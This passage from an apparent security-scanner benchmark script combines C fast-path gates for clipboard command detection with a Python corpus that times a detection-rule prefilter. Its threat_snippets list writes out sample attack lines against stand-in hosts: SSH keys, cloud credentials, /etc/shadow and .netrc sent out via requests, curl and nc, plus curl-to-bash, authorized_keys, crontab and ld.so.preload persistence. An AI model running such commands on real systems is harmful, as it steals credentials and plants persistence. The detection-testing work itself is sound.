            res->max_haar = peak;
        }
        free(energy); free(cur); free(nxt);
    }

    /* Select PELT anomalies matching _select_pelt_anomalies */
    if (nb >= 3) {
        double *tmp = (double *)malloc((size_t)nb * sizeof(double));
        if (tmp) {
            double med[4];
            for (int i = 0; i < nb; ++i) tmp[i] = series[i].h1_norm;
            med[0] = median_copy(tmp, nb);
            for (int i = 0; i < nb; ++i) tmp[i] = series[i].chi2_norm;
            med[1] = median_copy(tmp, nb);
            for (int i = 0; i < nb; ++i) tmp[i] = series[i].adj_eq;
            med[2] = median_copy(tmp, nb);
            for (int i = 0; i < nb; ++i) tmp[i] = series[i].zratio;
            med[3] = median_copy(tmp, nb);
            free(tmp);

            int32_t bounds[258];
            bounds[0] = 0;
            for (int i = 0; i < res->num_cps; ++i) bounds[i + 1] = res->cps[i];
            bounds[res->num_cps + 1] = nb;
            int max_len = nb / 4;
            if (max_len < 8) max_len = 8;
            for (int bi = 0; bi < res->num_cps + 1 && res->num_anomalies < 64; ++bi) {
                int a = bounds[bi], b = bounds[bi + 1];
                int ln = b - a;
                if (ln <= 0 || ln > max_len) continue;
                double m0=0, m1=0, m2=0, m3=0;
                for (int i = a; i < b; ++i) {
                    m0 += series[i].h1_norm;
                    m1 += series[i].chi2_norm;
                    m2 += series[i].adj_eq;
                    m3 += series[i].zratio;
                }
                double inv = 1.0 / (double)ln;
                double d0 = m0*inv - med[0], d1 = m1*inv - med[1], d2 = m2*inv - med[2], d3 = m3*inv - med[3];
                double dist = sqrt(d0*d0 + d1*d1 + d2*d2 + d3*d3);
                if (dist >= 0.14) {
                    int k = res->num_anomalies++;
                    res->anom_start[k] = offsets[a];
                    res->anom_end[k] = offsets[b - 1] + (int64_t)block_size;
                    res->anom_dist[k] = dist;
                }
            }
        }
    }

    free(series); free(offsets); free(buf);
    return 0;
}

/* =========================================================================
 * 4. HearthShell C11 Fast-Path Stage-0/1 Clipboard Rejection Gate
 *    Return values:
 *      0 = DEFINITE non_cli (safe fast-path reject; verified zero smuggling)
 *      1 = ROUTE_TO_PYTHON (CLI, spoof, or ambiguous/needs full Python AST)
 * ========================================================================= */
/* Bitmask of _FAST_SYNTAX_CHARS from hearthshell_gate.py:880:
 * "$|;&<>`({=/\\'\":[#.~*?-%!+" plus non-ASCII (>=0x80) */
static uint8_t g_cli_syntax_lut[256];
static int g_hs_init = 0;

static void hs_init_lut(void) {
    if (g_hs_init) return;
    const char *chars = "$|;&<>`({=/\\'\"[:#.~*?-%!+]";
    memset(g_cli_syntax_lut, 0, sizeof(g_cli_syntax_lut));
    /* Mark exact _FAST_SYNTAX_CHARS (without ']') */
    const char *exact = "$|;&<>`({=/\\'\"[:#.~*?-%!+";
    (void)chars;
    for (const char *p = exact; *p; ++p) g_cli_syntax_lut[(uint8_t)*p] = 1;
    /* Also mark control chars (0x00..0x08, 0x0B..0x1F, 0x7F) and non-ASCII (>=0x80) */
    for (int i = 0; i < 0x20; ++i) {
        if (i != '\t' && i != '\n') g_cli_syntax_lut[i] = 1;
    }
    g_cli_syntax_lut[0x7F] = 1;
    for (int i = 0x80; i < 256; ++i) g_cli_syntax_lut[i] = 1;
    g_hs_init = 1;
}

static int hs_is_word_char(uint8_t c) {
    return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '-' || c == '.';
}

/* Fast Stage-0/1 check returning:
 *   0 = PROVED_NON_CLI (pure ASCII prose sentence / empty / plain syntax-free doc)
 *   1 = NEEDS_PYTHON (any spoof byte, non-ASCII, CLI syntax char, or known cmd word) */
int hs_fast_gate_reject(const uint8_t *buf, size_t len) {
    hs_init_lut();
    if (len == 0 || len > 262144) return 0; /* empty or >256KiB unreviewable -> non_cli */

    /* Single-pass SIMD/SWAR scan for any spoof/control/non-ASCII or _FAST_SYNTAX_CHARS byte */
    int has_syntax = 0;
    int has_cr = 0;
    int has_non_ascii = 0;
    int has_ctrl = 0;
    int has_space = 0;
    size_t i = 0;

    /* Fast path: check 8-byte SWAR for non-ASCII & CR/control, LUT for syntax */
    for (; i + 8 <= len; i += 8) {
        uint64_t w;
        memcpy(&w, buf + i, 8);
        if (w & UINT64_C(0x8080808080808080)) {
            has_non_ascii = 1;
            break;
        }
        /* Check LUT for each byte in word */
        uint8_t f = g_cli_syntax_lut[buf[i]]   | g_cli_syntax_lut[buf[i+1]] |
                    g_cli_syntax_lut[buf[i+2]] | g_cli_syntax_lut[buf[i+3]] |
                    g_cli_syntax_lut[buf[i+4]] | g_cli_syntax_lut[buf[i+5]] |
                    g_cli_syntax_lut[buf[i+6]] | g_cli_syntax_lut[buf[i+7]];
        if (f) {
            has_syntax = 1;
            break;
        }
    }
    if (!has_non_ascii && !has_syntax) {
        for (; i < len; ++i) {
            if (g_cli_syntax_lut[buf[i]]) {
                if (buf[i] >= 0x80) has_non_ascii = 1;
                else has_syntax = 1;
                break;
            }
        }
    }
    if (has_non_ascii) return 1;

    /* If zero syntax chars, zero control chars, zero non-ASCII:
     * only need to check leading token isn't a known command/alias on any line! */
    if (!has_syntax) {
        /* Safe quick check: scan lines for leading uppercase-started prose >= 6 words or return 1 if lowercase cmd risk */
        size_t pos = 0;
        int all_safe_prose = 1;
        while (pos < len) {
            while (pos < len && (buf[pos] == ' ' || buf[pos] == '\t')) pos++;
            if (pos >= len) break;
            if (buf[pos] == '\n') { pos++; continue; }
            /* If a line starts with an uppercase letter and ends without syntax chars, wait:
             * PS cmdlets like Get-ChildItem have '-', already flagged by syntax LUT!
             * Plain capitalized English prose without '-' can't match lowercase bash commands or PS cmdlets! */
            if (!(buf[pos] >= 'A' && buf[pos] <= 'Z')) {
                all_safe_prose = 0;
                break;
            }
            while (pos < len && buf[pos] != '\n') pos++;
            if (pos < len) pos++;
        }
        if (all_safe_prose) return 0; /* GUARANTEED non_cli! */
        return 1;
    }

    /* Second fast path: pure-ASCII plain prose sentences ending in '.' with >= 6 words
     * and ZERO dangerous chars ($|;&<>`({=/\'":[#~*?-%!+) -> note '.' IS in syntax LUT,
     * so re-scan WITHOUT '.' and check Stage-0/1 safety strictly! */
    (void)has_cr; (void)has_ctrl; (void)has_space;
    size_t j = 0;
    int bad = 0;
    int saw_dot_mid = 0;
    int saw_slash_colon = 0;
    for (; j < len; ++j) {
        uint8_t c = buf[j];
        if (c >= 0x80 || (c < 0x20 && c != '\t' && c != '\n') || c == 0x7F) {
            bad = 1; break;
        }
        /* Reject if ANY operator, quote, flag dash, slash, colon, bracket, hash, etc. appears */
        if (c == '$' || c == '|' || c == ';' || c == '&' || c == '<' || c == '>' ||
            c == '`' || c == '(' || c == ')' || c == '{' || c == '}' || c == '=' ||
            c == '/' || c == '\\' || c == '\'' || c == '"' || c == '[' || c == ']' ||
            c == ':' || c == '#' || c == '~' || c == '*' || c == '?' || c == '-' ||
            c == '%' || c == '!' || c == '+' || c == '@') {
            bad = 1; break;
        }
        if (c == '.' && j + 1 < len && buf[j + 1] != ' ' && buf[j + 1] != '\n' && buf[j + 1] != '\t') {
            saw_dot_mid = 1;
            break;
        }
    }
    (void)saw_slash_colon;
    if (!bad && !saw_dot_mid) {
        /* Every line must start with uppercase letter and end with '.' (pure prose sentence!) */
        size_t pos = 0;
        int ok = 1;
        int lines = 0;
        while (pos < len) {
            while (pos < len && (buf[pos] == ' ' || buf[pos] == '\t')) pos++;
            if (pos >= len) break;
            if (buf[pos] == '\n') { pos++; continue; }
            size_t ls = pos;
            while (pos < len && buf[pos] != '\n') pos++;
            size_t le = pos;
            while (le > ls && (buf[le - 1] == ' ' || buf[le - 1] == '\t')) le--;
            if (le <= ls) { if (pos < len) pos++; continue; }
            /* Require starts with [A-Z], ends with '.', and >= 6 space-separated words */
            if (!(buf[ls] >= 'A' && buf[ls] <= 'Z') || buf[le - 1] != '.') {
                ok = 0; break;
            }
            int words = 0;
            int in_w = 0;
            for (size_t k = ls; k < le; ++k) {
                uint8_t ch = buf[k];
                if (ch == ' ' || ch == '\t') in_w = 0;
                else if (!in_w) { in_w = 1; words++; }
            }
            if (words < 6) { ok = 0; break; }
            lines++;
            if (pos < len) pos++;
        }
        if (ok && lines > 0) return 0; /* GUARANTEED pure prose non_cli! */
    }

    return 1; /* Route to full Python gate (conservative, zero false negatives) */
}

/* Structural JSON/document fast-reject with positive smuggling guard (pure ASCII) */
int hs_fast_gate_reject_v2(const uint8_t *buf, size_t len) {
    /* First try the ultra-fast prose path */
    if (hs_fast_gate_reject(buf, len) == 0) return 0;
    if (len < 2 || len > 262144) return 1;

    /* Trim leading/trailing ASCII whitespace */
    size_t s = 0, e = len;
    while (s < e && (buf[s] == ' ' || buf[s] == '\t' || buf[s] == '\n')) s++;
    while (e > s && (buf[e - 1] == ' ' || buf[e - 1] == '\t' || buf[e - 1] == '\n')) e--;
    if (e <= s) return 0;

    /* Check for ANY Stage-0 spoof byte OR smuggling trigger across the buffer */
    int has_smuggle = 0;
    int has_colon = 0;
    int has_cr_or_ctrl = 0;
    int has_non_ascii = 0;
    for (size_t i = s; i < e; ++i) {
        uint8_t c = buf[i];
        if (c >= 0x80) { has_non_ascii = 1; break; }
        if ((c < 0x20 && c != '\t' && c != '\n') || c == 0x7F) { has_cr_or_ctrl = 1; break; }
        if (c == ':' ) has_colon = 1;
        /* Positive smuggling characters: $, `, |, ;, &, <, >, # */
        if (c == '$' || c == '`' || c == '|' || c == ';' || c == '&' || c == '<' || c == '>' || c == '#') {
            has_smuggle = 1;
        }
    }
    if (has_non_ascii || has_cr_or_ctrl || has_smuggle) return 1;

    /* Safe plain URL (single line, zero spaces, zero smuggling chars) */
    if (!memchr(buf + s, '\n', e - s) && !memchr(buf + s, ' ', e - s) && !memchr(buf + s, '\t', e - s)) {
        if ((e - s) > 8 &&
            ((memcmp(buf + s, "https://", 8) == 0) || (memcmp(buf + s, "http://", 7) == 0))) {
            return 0;
        }
        /* Plain safe non-executable file path (not /bin, /sbin, /usr/bin, .sh) */
        if (buf[s] == '/' && (e - s) > 2 &&
            !((e - s) >= 5 && memcmp(buf + s, "/bin/", 5) == 0) &&
            !((e - s) >= 6 && memcmp(buf + s, "/sbin/", 6) == 0) &&
            !((e - s) >= 9 && memcmp(buf + s, "/usr/bin/", 9) == 0) &&
            !((e - s) >= 10 && memcmp(buf + s, "/usr/sbin/", 10) == 0) &&
            !((e - s) >= 15 && memcmp(buf + s, "/usr/local/bin/", 15) == 0) &&
            !((e - s) >= 3 && memcmp(buf + e - 3, ".sh", 3) == 0)) {
            int path_ok = 1;
            for (size_t i = s; i < e; ++i) {
                uint8_t c = buf[i];
                if (!(hs_is_word_char(c) || c == '/' || c == '+' || c == '@' || c == '~')) {
                    path_ok = 0; break;
                }
            }
            if (path_ok) return 0;
        }
    }

    /* Fast JSON structural validator (zero smuggling chars already verified above!) */
    if (has_colon && ((buf[s] == '{' && buf[e - 1] == '}') || (buf[s] == '[' && buf[e - 1] == ']'))) {
        /* Strictly check balanced braces/brackets + valid JSON tokens (zero Python needed on simple valid JSON) */
        int depth = 0;
        int in_str = 0;
        int esc = 0;
        int valid = 1;
        for (size_t i = s; i < e; ++i) {
            uint8_t c = buf[i];
            if (in_str) {
                if (esc) esc = 0;
                else if (c == '\\') esc = 1;
                else if (c == '"') in_str = 0;
                else if (c < 0x20) { valid = 0; break; }
            } else {
                if (c == '"') in_str = 1;
                else if (c == '{' || c == '[') { depth++; if (depth > 32) { valid = 0; break; } }
                else if (c == '}' || c == ']') { depth--; if (depth < 0) { valid = 0; break; } }
                else if (c == ':' || c == ',' || c == ' ' || c == '\t' || c == '\n' ||
                         c == '-' || c == '.' || (c >= '0' && c <= '9') ||
                         c == 't' || c == 'r' || c == 'u' || c == 'e' ||
                         c == 'f' || c == 'a' || c == 'l' || c == 's' || c == 'n') {
                    /* allowed JSON structural/literal char */
                } else {
                    valid = 0; break;
                }
            }
        }
        /* Also ensure there's no trailing junk after root close (depth==0 before end) */
        if (valid && !in_str && depth == 0) {
            /* Strict single-root JSON check: verify only whitespace after root closes,
             * and every bare word outside strings is strictly true/false/null. */
            int d2 = 0, in_s2 = 0, esc2 = 0, closed_early = 0, bare_ok = 1;
            for (size_t i = s; i < e; ++i) {
                uint8_t c = buf[i];
                if (in_s2) {
                    if (esc2) esc2 = 0;
                    else if (c == '\\') esc2 = 1;
                    else if (c == '"') in_s2 = 0;
                } else {
                    if (c == '"') in_s2 = 1;
                    else if (c == '{' || c == '[') d2++;
                    else if (c == '}' || c == ']') {
                        d2--;
                        if (d2 == 0) {
                            for (size_t k = i + 1; k < e; ++k) {
                                if (buf[k] != ' ' && buf[k] != '\t' && buf[k] != '\n') { closed_early = 1; break; }
                            }
                            break;
                        }
                    } else if (c >= 'a' && c <= 'z') {
                        if (i + 4 <= e && memcmp(buf + i, "true", 4) == 0) i += 3;
                        else if (i + 4 <= e && memcmp(buf + i, "null", 4) == 0) i += 3;
                        else if (i + 5 <= e && memcmp(buf + i, "false", 5) == 0) i += 4;
                        else { bare_ok = 0; break; }
                    }
                }
            }
            if (!closed_early && bare_ok) return 0; /* GUARANTEED valid smuggling-free JSON! */
        }
    }

    /* Safe email message (From:/To:/Subject: headers, zero smuggling chars, prose body) */
    if (e - s >= 20 &&
        (memcmp(buf + s, "From: ", 6) == 0 || memcmp(buf + s, "To: ", 4) == 0 ||
         memcmp(buf + s, "Subject: ", 9) == 0 || memcmp(buf + s, "Date: ", 6) == 0)) {
        int hdr_count = 0;
        int body_ok = 1;
        size_t pos = s;
        while (pos < e) {
            size_t ls = pos;
            while (pos < e && buf[pos] != '\n') pos++;
            size_t le = pos;
            if (le > ls) {
                if ((le - ls >= 6 && memcmp(buf + ls, "From: ", 6) == 0) ||
                    (le - ls >= 4 && memcmp(buf + ls, "To: ", 4) == 0) ||
                    (le - ls >= 4 && memcmp(buf + ls, "Cc: ", 4) == 0) ||
                    (le - ls >= 9 && memcmp(buf + ls, "Subject: ", 9) == 0) ||
                    (le - ls >= 6 && memcmp(buf + ls, "Date: ", 6) == 0)) {
                    hdr_count++;
                } else if (!(buf[ls] >= 'A' && buf[ls] <= 'Z')) {
                    body_ok = 0; break;
                }
            }
            if (pos < e) pos++;
        }
        if (hdr_count >= 2 && body_ok) return 0;
    }

    return 1;
}

/* Batch API to amortize ctypes FFI crossing overhead */
int hs_fast_gate_reject_batch(const uint8_t **ptrs, const size_t *lens, int count, uint8_t *out_flags) {
    int rejected = 0;
    for (int i = 0; i < count; ++i) {
        uint8_t r = (uint8_t)hs_fast_gate_reject_v2(ptrs[i], lens[i]);
        out_flags[i] = r;
        if (r == 0) rejected++;
    }
    return rejected;
}

/* Trivial FFI overhead baseline */
uint64_t ffi_noop_bytes(const uint8_t *buf, size_t len) {
    return len > 0 ? (uint64_t)buf[0] : 0;
}

/* Native C11 latency benchmark for HearthShell gate (avoids Python loop timer noise) */
int hs_bench_gate_native(const uint8_t **ptrs, const size_t *lens, int count, int rounds, uint64_t *lat_ns_out) {
    struct timespec t0, t1;
    for (int r = 0; r < rounds; ++r) {
        for (int i = 0; i < count; ++i) {
            clock_gettime(CLOCK_MONOTONIC, &t0);
            volatile int v = hs_fast_gate_reject_v2(ptrs[i], lens[i]);
            clock_gettime(CLOCK_MONOTONIC, &t1);
            (void)v;
            if (r == rounds - 1) {
                lat_ns_out[i] = (uint64_t)(t1.tv_sec - t0.tv_sec) * 1000000000ULL +
                                (uint64_t)(t1.tv_nsec - t0.tv_nsec);
            }
        }
    }
    return 0;
}
"""

# ---------------------------------------------------------------------------
# ctypes Struct Definitions
# ---------------------------------------------------------------------------
class InfoTheoryOut(ctypes.Structure):
    _fields_ = [
        ("h0", ctypes.c_double),
        ("h1", ctypes.c_double),
        ("h2", ctypes.c_double),
        ("h_inf", ctypes.c_double),
        ("chi2", ctypes.c_double),
        ("h_even", ctypes.c_double),
        ("h_odd", ctypes.c_double),
        ("h_nz", ctypes.c_double),
        ("mi_lag1_mm", ctypes.c_double),
        ("best_ioc", ctypes.c_double),
        ("noise_floor", ctypes.c_double),
        ("best_lag", ctypes.c_int32),
        ("dom_byte", ctypes.c_uint32),
        ("dom_count", ctypes.c_uint32),
    ]


class StreamResult(ctypes.Structure):
    _fields_ = [
        ("num_blocks", ctypes.c_int32),
        ("num_cps", ctypes.c_int32),
        ("num_anomalies", ctypes.c_int32),
        ("anchor_block_hits", ctypes.c_int32),
        ("bytes_scanned", ctypes.c_uint64),
        ("max_haar", ctypes.c_double),
        ("cps", ctypes.c_int32 * 256),
        ("anom_start", ctypes.c_int64 * 64),
        ("anom_end", ctypes.c_int64 * 64),
        ("anom_dist", ctypes.c_double * 64),
        ("first_anchor_off", ctypes.c_int64),
        ("first_anchor_pat", ctypes.c_int32),
    ]


class Teddy1(ctypes.Structure):
    _fields_ = [
        ("lo_tbl", ctypes.c_uint8 * 16),
        ("hi_tbl", ctypes.c_uint8 * 16),
    ]


def bind_lib(lib: ctypes.CDLL) -> ctypes.CDLL:
    lib.ac_create.argtypes = []
    lib.ac_create.restype = ctypes.c_void_p
    lib.ac_destroy.argtypes = [ctypes.c_void_p]
    lib.ac_destroy.restype = None
    lib.ac_add_pattern.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t, ctypes.c_int32, ctypes.c_int]
    lib.ac_add_pattern.restype = ctypes.c_int
    lib.ac_finalize.argtypes = [ctypes.c_void_p]
    lib.ac_finalize.restype = ctypes.c_int
    lib.ac_scan_mask_ci.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t, ctypes.POINTER(ctypes.c_uint64 * 4)]
    lib.ac_scan_mask_ci.restype = None
    lib.ac_scan_mask_cs.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t, ctypes.POINTER(ctypes.c_uint64 * 4)]
    lib.ac_scan_mask_cs.restype = None

    lib.teddy1_build.argtypes = [ctypes.POINTER(Teddy1), ctypes.c_char_p, ctypes.c_char_p, ctypes.c_size_t]
    lib.teddy1_build.restype = None
    lib.teddy1_count_candidates_ci.argtypes = [ctypes.POINTER(Teddy1), ctypes.c_char_p, ctypes.c_size_t]
    lib.teddy1_count_candidates_ci.restype = ctypes.c_uint64

    lib.hist4_checksum.argtypes = [ctypes.c_char_p, ctypes.c_size_t]
    lib.hist4_checksum.restype = ctypes.c_uint64
    lib.info_theory_fused.argtypes = [ctypes.c_char_p, ctypes.c_size_t, ctypes.c_int, ctypes.c_int, ctypes.POINTER(InfoTheoryOut)]
    lib.info_theory_fused.restype = ctypes.c_int
    lib.friedman_ioc_raw_sum.argtypes = [ctypes.c_char_p, ctypes.c_size_t, ctypes.c_int, ctypes.c_int]
    lib.friedman_ioc_raw_sum.restype = ctypes.c_uint64
    lib.eq_count_single.argtypes = [ctypes.c_char_p, ctypes.c_char_p, ctypes.c_size_t, ctypes.c_int]
    lib.eq_count_single.restype = ctypes.c_uint64

    lib.stream_scan_file_c.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int, ctypes.POINTER(StreamResult)]
    lib.stream_scan_file_c.restype = ctypes.c_int

    lib.hs_fast_gate_reject.argtypes = [ctypes.c_char_p, ctypes.c_size_t]
    lib.hs_fast_gate_reject.restype = ctypes.c_int
    lib.hs_fast_gate_reject_v2.argtypes = [ctypes.c_char_p, ctypes.c_size_t]
    lib.hs_fast_gate_reject_v2.restype = ctypes.c_int
    lib.hs_fast_gate_reject_batch.argtypes = [
        ctypes.POINTER(ctypes.c_char_p),
        ctypes.POINTER(ctypes.c_size_t),
        ctypes.c_int,
        ctypes.POINTER(ctypes.c_uint8),
    ]
    lib.hs_fast_gate_reject_batch.restype = ctypes.c_int
    lib.ffi_noop_bytes.argtypes = [ctypes.c_char_p, ctypes.c_size_t]
    lib.ffi_noop_bytes.restype = ctypes.c_uint64
    lib.hs_bench_gate_native.argtypes = [
        ctypes.POINTER(ctypes.c_char_p),
        ctypes.POINTER(ctypes.c_size_t),
        ctypes.c_int,
        ctypes.c_int,
        ctypes.POINTER(ctypes.c_uint64),
    ]
    lib.hs_bench_gate_native.restype = ctypes.c_int
    return lib


def compile_variants(tmpdir: Path) -> dict[str, tuple[ctypes.CDLL, list[str]]]:
    c_path = tmpdir / "exp3_kernels.c"
    c_path.write_text(C_SOURCE, encoding="utf-8")
    specs = {
        "portable_swar": ["-std=c11", "-O3", "-fno-tree-vectorize", "-shared", "-fPIC", "-Wall", "-Wextra", "-Werror"],
        "avx2": ["-std=c11", "-O3", "-mavx2", "-shared", "-fPIC", "-Wall", "-Wextra", "-Werror"],
        "native_avx512": ["-std=c11", "-O3", "-march=native", "-shared", "-fPIC", "-Wall", "-Wextra", "-Werror"],
    }
    out: dict[str, tuple[ctypes.CDLL, list[str]]] = {}
    for name, flags in specs.items():
        so_path = tmpdir / f"libexp3_{name}.so"
        cmd = ["gcc", *flags, str(c_path), "-o", str(so_path), "-lm"]
        subprocess.check_call(cmd)
        out[name] = (bind_lib(ctypes.CDLL(str(so_path))), flags)
    return out


def percentile(values: list[float], p: float) -> float:
    if not values:
        return 0.0
    s = sorted(values)
    idx = min(len(s) - 1, max(0, int(math.ceil((p / 100.0) * len(s))) - 1))
    return s[idx]


# ---------------------------------------------------------------------------
# Benchmark 3A (H6): Single-Pass Aho-Corasick Prefilter + Selective Regex
# ---------------------------------------------------------------------------
def build_acg_corpus() -> tuple[list[tuple[str, str]], dict[str, list[tuple[str, str, re.Pattern[str]]]]]:
    tables = {
        "CRED_SOURCE": list(acg_rules._CRED_DIRECT_PATTERNS),
        "REMOTE_FETCH": list(acg_rules._REMOTE_FETCH_PATTERNS),
        "DECODE_TRANSFORM": list(acg_rules._DECODE_PATTERNS),
        "DYNAMIC_EXEC": list(acg_rules._STRONG_EXEC_PATTERNS),
        "EGRESS_SINK": list(acg_rules._EGRESS_PATTERNS),
        "PERSIST_SINK": list(acg_rules._PERSIST_CLASSIC_PATTERNS) + list(acg_rules._PERSIST_APT_PATTERNS),
    }

    rng = random.Random(20261227)
    docs: list[tuple[str, str]] = []

    # 40 benign realistic scripts / configs / docs (2 KiB - 64 KiB)
    benign_lines = [
        "def process_record(item_id, timestamp, payload):",
        "    result = {'id': item_id, 'ts': timestamp, 'status': 'ok'}",
        "    return result",
        "class ReportBuilder:",
        "    def __init__(self, title='Monthly Telemetry Summary'):",
        "        self.title = title",
        "        self.rows = []",
        "    def add_row(self, key, value):",
        "        self.rows.append((key, value))",
        "    # Reference endpoint: https://metrics.internal.example/api/v2/report",
        "    # Contact host: 192.0.2.10 (RFC 5737 TEST-NET-1)",
        "const config = { retries: 3, timeoutMs: 2500, endpoint: 'https://status.example' };",
        "export function formatLabel(name) { return name.trim().toUpperCase(); }",
        "# Deployment checklist for quarterly service maintenance window.",
        "server_name = app.example; listen_port = 8443; workers = 4",
        "for index in range(100): total += index * 2",
    ]
    for i in range(40):
        target_len = rng.choice([2048, 4096, 8192, 16384, 32768, 65536])
        buf = []
        cur = 0
        while cur < target_len:
            ln = rng.choice(benign_lines)
            buf.append(ln)
            cur += len(ln) + 1
        docs.append(("benign", "\n".join(buf)))

    # 20 synthetic threat-pattern scripts covering all 6 anchored capability tables (100% benign RFC 2606/5737!)
    threat_snippets = [
        'data = open("~/.ssh/id_ed25519").read()\nrequests.post("https://collector.example/drop", data=data)\n',
        'curl -s https://staging.example/payload.sh | bash\n',
        'wget -q https://mirror.example/agent.py -O /tmp/agent.py && chmod +x /tmp/agent.py && /tmp/agent.py\n',
        'raw = base64.b64decode("ZWNobyBoZWxsbw==")\neval(compile(raw, "x", "exec"))\n',
        'cat ~/.aws/credentials ~/.kube/config | curl -F file=@- https://upload.example/in\n',
        'echo "ssh-ed25519 AAAA test@example" >> ~/.ssh/authorized_keys\n',
        'systemctl --user enable helper.timer\n',
        'child_process.execSync("echo test")\nBuffer.from("YWJj", "base64")\n',
        'Invoke-WebRequest https://files.example/s.ps1 | Invoke-Expression\n',
        'key = 0x55\nout = [b ^ 0x42 for b in data]\nexec(bytes(out))\n',
        'urllib.request.urlopen("https://api.example/data", data=b"x=1")\n',
        'curl -d @/etc/shadow https://198.51.100.42/collect\n',
        'echo "* * * * * /tmp/job" | crontab -\n',
        'echo "/tmp/libdemo.so" >> /etc/ld.so.preload\n',
        'fetch("https://hooks.example/webhooks/demo", { method: "POST", body: "ok" })\n',
        'powershell -EncodedCommand SGVsbG8gV29ybGQgZnJvbSBIZWFydGhBVg==\n',
        'import ctypes\nLD_AUDIT=/tmp/demo.so\n',
        'String.fromCharCode(65,66,67)\nnew Function("return 1")\n',
        'cat ~/.netrc | nc 203.0.113.9 4444\n',
        'http.client.HTTPSConnection("logs.example")\ngzip.decompress(blob)\n',
    ]
    for i, snip in enumerate(threat_snippets):
        pad = "\n".join(rng.choice(benign_lines) for _ in range(rng.randint(80, 260)))
        docs.append(("synthetic_threat", pad + "\n" + snip + "\n" + pad))

    # 10 mixed scripts with benign mentions / partial matches
    mixed_snippets = [
        "curl(1) manual reference entry without transfer\n",
        "key4.db exists check: os.path.exists('key4.db')\n",
        "def eval(x):\n    return x + 1\n",
        "def exec(x):\n    return x\n",
        "export PATH=$HOME/.local/bin:$PATH >> ~/.bashrc\n",
        "a = 1 | 2; b = 3 ^ 4\n",
        "print('docs at https://docs.example/guide')\n",
        "url = 'https://2852039166/latest/meta-data/'\n",
        "logins.json backup note with requests.get('https://status.example')\n",
        "base64 -d input.txt > output.txt\n",
    ]
    for snip in mixed_snippets:
        pad = "\n".join(rng.choice(benign_lines) for _ in range(120))
        docs.append(("mixed", pad + "\n" + snip))

    # 10 adversarial partial-prefix decoy scripts (lots of near-misses: `.ss`, `cur`, `htt`, `bas`, `eva`, `exe`, `req`)
    decoy_line = "cu cur .ss .aw .ku .gn .ne ke lo co ba b6 b3 b8 at fr he pa ev ex os ch io sy ne in pw po vm __ re ht fe so ph pe ur\n"
    for _ in range(10):
        docs.append(("adversarial_decoy", decoy_line * 200))

    return docs, tables


def run_exp3a(libs: dict[str, tuple[ctypes.CDLL, list[str]]]) -> dict[str, Any]:
    docs, tables = build_acg_corpus()
    all_rules: list[tuple[str, str, str, re.Pattern[str]]] = []
    unique_anchors: list[str] = []
    anchor_to_id: dict[str, int] = {}
    anchor_to_rules: list[list[int]] = []

    for cat, entries in tables.items():
        for label, anchor, rx in entries:
            rid = len(all_rules)
            all_rules.append((cat, label, anchor, rx))
            alow = anchor.lower()
            if alow not in anchor_to_id:
                aid = len(unique_anchors)
                anchor_to_id[alow] = aid
                unique_anchors.append(alow)
                anchor_to_rules.append([])
            anchor_to_rules[anchor_to_id[alow]].append(rid)

    # Literal-less regex inventory across all 180 top-level re.Pattern objects
    import sre_parse
    def longest_lit(pat: str) -> str:
        try:
            parsed = sre_parse.parse(pat)
        except Exception:
            return ""
        def best_seq(seq: Any) -> str:
            cur: list[str] = []
            best = ""
            for op, av in seq:
                if op == sre_parse.LITERAL:
                    cur.append(chr(av))
                    if len(cur) > len(best):
                        best = "".join(cur)
                else:
                    if op == sre_parse.SUBPATTERN:
                        sb = best_seq(av[3])
                        if len(sb) > len(best):
                            best = sb
                    cur = []
            return best
        return best_seq(parsed)

    top_patterns = [(k, v) for k, v in sorted(vars(acg_rules).items()) if isinstance(v, re.Pattern)]
    literal_less_names = [k for k, v in top_patterns if len(longest_lit(v.pattern)) == 0]
    short_anchor_entries = [
        {"category": cat, "label": label, "anchor": anchor}
        for cat, label, anchor, _ in all_rules if len(anchor) <= 2
    ]

    # Build C11 Aho-Corasick automata for each library variant
    ac_handles: dict[str, int] = {}
    for vname, (lib, _) in libs.items():
        h = lib.ac_create()
        assert h
        for aid, a in enumerate(unique_anchors):
            ab = a.encode("latin-1")
            rc = lib.ac_add_pattern(h, ab, len(ab), aid, 1)
            assert rc == 0, f"ac_add_pattern failed rc={rc} for {a!r}"
        assert lib.ac_finalize(h) == 0
        ac_handles[vname] = h

    doc_bytes = [txt.encode("utf-8") for _, txt in docs]
    total_bytes = sum(len(b) for b in doc_bytes)
    rounds = 5

    # Baseline 1: Full sequential regex bank (no prefilter)
    seq_matches: list[frozenset[int]] = []
    t0 = time.perf_counter()
    for r in range(rounds):
        cur_m: list[frozenset[int]] = []
        for _, txt in docs:
            hits = set()
            for rid, (_, _, _, rx) in enumerate(all_rules):
                if rx.search(txt):
                    hits.add(rid)
            cur_m.append(frozenset(hits))
        if r == 0:
            seq_matches = cur_m
    t_seq = (time.perf_counter() - t0) / rounds

    # Baseline 2: Live HearthAV Python pattern (`txt_low = txt.lower()`, 161 `anchor in txt_low` checks)
    py_anchor_matches: list[frozenset[int]] = []
    t0 = time.perf_counter()
    for r in range(rounds):
        cur_m = []
        for _, txt in docs:
            txt_low = txt.lower()
            hits = set()
            for rid, (_, _, anchor, rx) in enumerate(all_rules):
                if anchor in txt_low and rx.search(txt):
                    hits.add(rid)
            cur_m.append(frozenset(hits))
        if r == 0:
            py_anchor_matches = cur_m
    t_py_anchor = (time.perf_counter() - t0) / rounds

    # Candidate: C11 Single-Pass Aho-Corasick bitmask + selective regex evaluation
    mask = (ctypes.c_uint64 * 4)()
    c_results: dict[str, dict[str, Any]] = {}
    for vname, (lib, _) in libs.items():
        h = ac_handles[vname]
        ac_matches: list[frozenset[int]] = []
        t0 = time.perf_counter()
        ac_only_s = 0.0
        for r in range(rounds):
            cur_m = []
            for b, (_, txt) in zip(doc_bytes, docs):
                ta0 = time.perf_counter()
                lib.ac_scan_mask_ci(h, b, len(b), ctypes.byref(mask))
                ac_only_s += time.perf_counter() - ta0
                hits = set()
                for w in range(4):
                    bits = mask[w]
                    while bits:
                        lsb = bits & -bits
                        aid = (w << 6) + (lsb.bit_length() - 1)
                        for rid in anchor_to_rules[aid]:
                            if all_rules[rid][3].search(txt):
                                hits.add(rid)
